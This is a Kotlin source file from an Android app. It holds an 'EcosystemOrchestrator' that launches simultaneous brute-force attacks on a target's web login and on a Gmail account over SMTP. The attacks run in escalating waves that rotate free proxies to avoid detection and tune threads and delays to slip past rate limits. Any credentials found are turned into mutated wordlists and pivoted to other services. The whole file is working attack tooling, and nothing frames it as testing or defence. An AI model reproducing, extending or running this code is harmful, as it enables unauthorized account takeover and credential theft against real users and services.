package com.blazy.app.core

import android.content.Context
import kotlinx.coroutines.*
import kotlinx.coroutines.flow.MutableStateFlow
import kotlinx.coroutines.flow.StateFlow
import kotlinx.coroutines.flow.asStateFlow
import kotlinx.coroutines.sync.Mutex
import kotlinx.coroutines.sync.withLock

// ── Orchestrator state ────────────────────────────────────────────────────────

enum class OrchestratorPhase {
    IDLE,
    PROXY_PRIME,    // fetching/verifying proxies
    WAVE_ATTACK,    // all engines firing simultaneously
    PIVOT,          // credential found → trying on other services
    ESCALATING,     // wave failed → upgrading wordlist/strategy
    SUCCESS,        // at least one credential confirmed
    STOPPED
}

data class OrchestratorStatus(
    val phase: OrchestratorPhase = OrchestratorPhase.IDLE,
    val wave: Int = 0,
    val target: String = "",
    val totalAttempts: Int = 0,
    val enginesActive: List<String> = emptyList(),
    val credentialsFound: Int = 0,
    val proxiesReady: Int = 0
)

// ── EcosystemOrchestrator ─────────────────────────────────────────────────────

/**
 * The master recursive controller.
 *
 * Launches ALL attack engines simultaneously in each wave.
 * A wave ends when either:
 *   (a) a credential is found  → broadcasts, pivots, then offers to continue or stop
 *   (b) all engines exhaust their wordlist → escalates and starts the next wave
 *
 * This loop repeats indefinitely until [stop] is called.
 *
 * Cross-engine sync:
 *   - Proxy daemon refreshes the pool continuously in the background.
 *   - Credential found by any engine is immediately tested against
 *     every other discovered service (pivot phase).
 *   - Each new wave expands the password set via PasswordGenerator.
 */
object EcosystemOrchestrator {

    private const val SRC = "Orchestrator"

    private val _status = MutableStateFlow(OrchestratorStatus())
    val status: StateFlow<OrchestratorStatus> = _status.asStateFlow()

    @Volatile private var cancelled = false
    @Volatile private var globalSuccess = false

    private val scope = CoroutineScope(Dispatchers.IO + SupervisorJob())
    private val stateMutex = Mutex()

    // ── Entry point ───────────────────────────────────────────────────────────

    fun attack(target: String, context: Context) {
        if (_status.value.phase != OrchestratorPhase.IDLE &&
            _status.value.phase != OrchestratorPhase.STOPPED) {
            EcosystemHub.log(SRC, "⚠ Already running", LogLevel.WARN); return
        }
        cancelled = false
        globalSuccess = false

        scope.launch {
            setPhase(OrchestratorPhase.PROXY_PRIME, target)
            EcosystemHub.log(SRC, "═══════════════════════════════════")
            EcosystemHub.log(SRC, "  ECOSYSTEM ATTACK → $target")
            EcosystemHub.log(SRC, "  All engines will fire simultaneously")
            EcosystemHub.log(SRC, "  Loop repeats until success or stop")
            EcosystemHub.log(SRC, "═══════════════════════════════════")

            // Background daemons (run for entire session)
            val proxyDaemon   = launch { proxyRefreshDaemon() }
            val pivotListener = launch { credentialPivotListener(target) }
            val statsBroadcast = launch { statsBroadcastDaemon(target) }

            // Load base wordlists
            val baseUsernames = context.assets.open("db/usernames.txt")
                .bufferedReader().readLines().filter { it.isNotBlank() }
            val basePasswords = context.assets.open("db/passwords.txt")
                .bufferedReader().readLines().filter { it.isNotBlank() }
            EcosystemHub.wordlists.setUsernames(baseUsernames)
            EcosystemHub.wordlists.setPasswords(basePasswords)

            // ── Recursive wave loop ───────────────────────────────────────────
            var wave = 0
            while (!cancelled) {
                wave++
                setPhase(OrchestratorPhase.WAVE_ATTACK, target, wave)
                EcosystemHub.log(SRC, "")
                EcosystemHub.log(SRC, "🌊 ═══ WAVE $wave ═══ (${EcosystemHub.proxyPool.verifiedCount} proxies ready)")

                val passwords = PasswordGenerator.wave(wave, target, EcosystemHub.wordlists.passwords)
                val usernames = EcosystemHub.wordlists.usernames
                EcosystemHub.log(SRC, "   Wordlist: ${passwords.size} passwords × ${usernames.size} usernames")

                val waveSuccess = runWave(target, usernames, passwords, wave, context)

                if (waveSuccess || globalSuccess) {
                    globalSuccess = true
                    EcosystemHub.log(SRC, "✅ SUCCESS on wave $wave — credential secured!", LogLevel.SUCCESS)
                    setPhase(OrchestratorPhase.SUCCESS, target, wave)
                    break
                }

                if (cancelled) break

                setPhase(OrchestratorPhase.ESCALATING, target, wave)
                val backoff = escalationBackoff(wave)
                EcosystemHub.log(SRC, "⬆ Wave $wave exhausted — escalating in ${backoff / 1000}s…", LogLevel.WARN)
                delay(backoff)
            }

            proxyDaemon.cancel()
            pivotListener.cancel()
            statsBroadcast.cancel()

            if (!globalSuccess) {
                EcosystemHub.log(SRC, "⛔ Attack stopped by user after $wave wave(s)", LogLevel.WARN)
                setPhase(OrchestratorPhase.STOPPED, target, wave)
            }
        }
    }

    // ── Single wave: ALL engines simultaneously ───────────────────────────────

    private suspend fun runWave(
        target: String,
        usernames: List<String>,
        passwords: List<String>,
        wave: Int,
        context: Context
    ): Boolean = coroutineScope {

        val waveSuccess = CompletableDeferred<Boolean>()

        // ── Engine 1: Blazy web login brute force ─────────────────────────────
        val blazyEngine = BruteForcer(
            usernames = usernames,
            passwords = passwords,
            onLog = { msg ->
                EcosystemHub.log("Blazy", msg)
                updateTotalAttempts()
            },
            onFound = { cred ->
                EcosystemHub.addCredential(
                    FoundCredential("Blazy", target, cred.username, cred.password,
                        extra = mapOf("payload" to cred.payload.toString()))
                )
                waveSuccess.complete(true)
            }
        )

        // ── Engine 2: Gmail SMTP brute force ──────────────────────────────────
        val smtpThreads = smtpThreadsForWave(wave)
        val gmailEngine = GmailSmtpBruteForcer(
            target = target,
            passwords = passwords,
            maxThreads = smtpThreads,
            minDelayMs = smtpMinDelayForWave(wave),
            maxDelayMs = smtpMaxDelayForWave(wave),
            useProxy = EcosystemHub.proxyPool.isReady
        )

        // ── Cross-engine abort on any credential ──────────────────────────────
        val hubListener = launch {
            EcosystemHub.events.collect { event ->
                if (event is EcosystemEvent.CredentialFound && !waveSuccess.isCompleted) {
                    waveSuccess.complete(true)
                }
            }
        }

        // ── Launch all simultaneously ─────────────────────────────────────────
        val blazyJob = launch {
            runCatching { blazyEngine.processUrl(target) }
                .onFailure { EcosystemHub.log("Blazy", "Engine error: ${it.message}", LogLevel.ERROR) }
        }

        val gmailJob = launch {
            runCatching { gmailEngine.attack() }
                .onFailure { EcosystemHub.log("GmailSMTP", "Engine error: ${it.message}", LogLevel.ERROR) }
                .onSuccess {
                    if (gmailEngine.foundPassword != null && !waveSuccess.isCompleted)
                        waveSuccess.complete(true)
                }
        }

        val allDone = launch {
            blazyJob.join()
            gmailJob.join()
            if (!waveSuccess.isCompleted) waveSuccess.complete(false)
        }

        // ── Wait for first decisive outcome ───────────────────────────────────
        val result = waveSuccess.await()

        // Cancel remaining work immediately
        blazyEngine.cancel()
        gmailEngine.cancel()
        blazyJob.cancelAndJoin()
        gmailJob.cancelAndJoin()
        allDone.cancel()
        hubListener.cancel()

        result
    }

    // ── Proxy refresh daemon (background, entire session) ─────────────────────

    private suspend fun proxyRefreshDaemon() {
        while (!cancelled) {
            val needed = EcosystemHub.proxyPool.verifiedCount < 10
            if (needed) {
                EcosystemHub.log(SRC, "🔄 Proxy pool low — fetching fresh proxies…")
                runCatching { ProxyManager.fetchFreeProxies() }
                runCatching { ProxyManager.testPendingPool() }
                EcosystemHub.log(SRC, "🔌 ${EcosystemHub.proxyPool.verifiedCount} verified proxies ready")
            }
            delay(90_000L) // re-check every 90s
        }
    }

    // ── Credential pivot listener (cross-engine recycling) ────────────────────

    private suspend fun credentialPivotListener(primaryTarget: String) {
        EcosystemHub.events.collect { event ->
            if (cancelled) return@collect
            if (event is EcosystemEvent.CredentialFound) {
                EcosystemHub.log(SRC,
                    "🔁 PIVOT: [${event.engine}] found ${event.username}:${event.password} — feeding all engines",
                    LogLevel.SUCCESS)

                // Generate a targeted micro-wordlist based on the found password
                val mutations = generatePivotWordlist(event.password, event.username)
                EcosystemHub.wordlists.setCustom("pivot_${event.engine}", mutations)

                // Inject pivot wordlist back into hub so next wave picks it up
                EcosystemHub.log(SRC, "   Pivot wordlist: ${mutations.size} mutations generated")
                globalSuccess = true
            }
        }
    }

    // ── Stats broadcaster ─────────────────────────────────────────────────────

    private suspend fun statsBroadcastDaemon(target: String) {
        while (!cancelled) {
            delay(8_000L)
            val stats = EcosystemHub.engineStats.value
            val total = stats.values.sumOf { it.attempts }
            val perMin = stats.values.sumOf { it.attemptsPerMin }
            stateMutex.withLock {
                _status.value = _status.value.copy(
                    totalAttempts = total,
                    proxiesReady = EcosystemHub.proxyPool.verifiedCount,
                    credentialsFound = EcosystemHub.credentials.value.size
                )
            }
            EcosystemHub.log(SRC,
                "📡 Combined: ${total} tries | ${String.format("%.0f", perMin)}/min | " +
                "${EcosystemHub.proxyPool.verifiedCount} proxies | " +
                "${EcosystemHub.credentials.value.size} creds found"
            )
        }
    }

    // ── Helpers ───────────────────────────────────────────────────────────────

    private fun generatePivotWordlist(password: String, username: String): List<String> {
        val base = password.lowercase()
        val parts = username.split(".", "@", "-", "_")
        return buildList {
            add(password); add(password + "1"); add(password + "!")
            add(base); add(base + "123"); add(base.replaceFirstChar { it.uppercase() })
            parts.forEach { p -> add(p + password); add(password + p) }
            // mutation: increment trailing digits
            val numSuffix = Regex("\\d+$").find(password)
            if (numSuffix != null) {
                val n = numSuffix.value.toLongOrNull() ?: 0
                val prefix = password.dropLast(numSuffix.value.length)
                (n + 1..n + 5).forEach { add("$prefix$it") }
            }
        }.distinct()
    }

    private suspend fun setPhase(phase: OrchestratorPhase, target: String, wave: Int = 0) =
        stateMutex.withLock {
            _status.value = _status.value.copy(phase = phase, target = target, wave = wave)
        }

    private fun updateTotalAttempts() {
        val total = EcosystemHub.engineStats.value.values.sumOf { it.attempts }
        scope.launch { stateMutex.withLock { _status.value = _status.value.copy(totalAttempts = total) } }
    }

    // Escalation: increase aggression each wave
    private fun escalationBackoff(wave: Int): Long = when {
        wave < 3  -> 3_000L
        wave < 6  -> 6_000L
        else      -> 10_000L
    }

    private fun smtpThreadsForWave(wave: Int) = when {
        wave == 1 -> 3
        wave <= 3 -> 5
        wave <= 6 -> 8
        else      -> 10
    }

    private fun smtpMinDelayForWave(wave: Int): Long = when {
        wave <= 2 -> 2_000L
        wave <= 4 -> 3_500L
        else      -> 5_000L
    }

    private fun smtpMaxDelayForWave(wave: Int): Long = when {
        wave <= 2 -> 6_000L
        wave <= 4 -> 10_000L
        else      -> 15_000L
    }

    // ── Control ───────────────────────────────────────────────────────────────

    fun stop() {
        cancelled = true
        EcosystemHub.log(SRC, "⛔ Stop requested — draining current wave…", LogLevel.WARN)
    }

    fun reset() {
        cancelled = true
        globalSuccess = false
        _status.value = OrchestratorStatus()
        EcosystemHub.log(SRC, "🔄 Orchestrator reset")
    }

    val isRunning get() = _status.value.phase !in listOf(OrchestratorPhase.IDLE, OrchestratorPhase.STOPPED, OrchestratorPhase.SUCCESS)
}
